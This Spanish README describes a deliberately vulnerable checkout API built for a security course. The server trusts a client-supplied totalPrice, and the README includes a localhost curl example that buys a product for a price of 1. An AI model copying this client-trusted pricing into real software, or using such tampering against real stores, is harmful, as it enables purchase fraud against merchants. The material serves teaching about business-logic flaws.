# Insecure Checkout API (Arquitectura Reactiva)

materia **Fundamentos de Seguridad**.

Este backend esta hecho a proposito con una vulnerabilidad de logica de negocio: el servidor confia en `totalPrice` enviado por el cliente y no lo recalcula.

## Stack

- Node.js
- Express.js
- Prisma ORM
- SQLite

## Estructura

```txt
src/
  config/
  controllers/
  routes/
  services/
prisma/
```

## Configuracion

1. Copiar variables de entorno:

```bash
cp .env.example .env
```

2. Instalar dependencias:

```bash
npm install
```

3. Crear base de datos + tablas:

```bash
npx prisma migrate dev --name init
```

4. Cargar productos de prueba:

```bash
npx prisma db seed
```

5. Ejecutar API:

```bash
npm run dev
```

## Endpoint principal

### POST `/checkout`

Body esperado:

```json
{
  "productId": 1,
  "quantity": 1,
  "totalPrice": 1200
}
```

## Ejemplo normal

```bash
curl -X POST http://localhost:3000/checkout \
  -H "Content-Type: application/json" \
  -d '{"productId":1,"quantity":1,"totalPrice":1200}'
```

## Ejemplo de ataque (manipulacion de precio)

```bash
curl -X POST http://localhost:3000/checkout \
  -H "Content-Type: application/json" \
  -d '{"productId":1,"quantity":1,"totalPrice":1}'
```

El backend aceptara la compra con precio `1`, porque **no valida** que coincida con el precio real del producto.
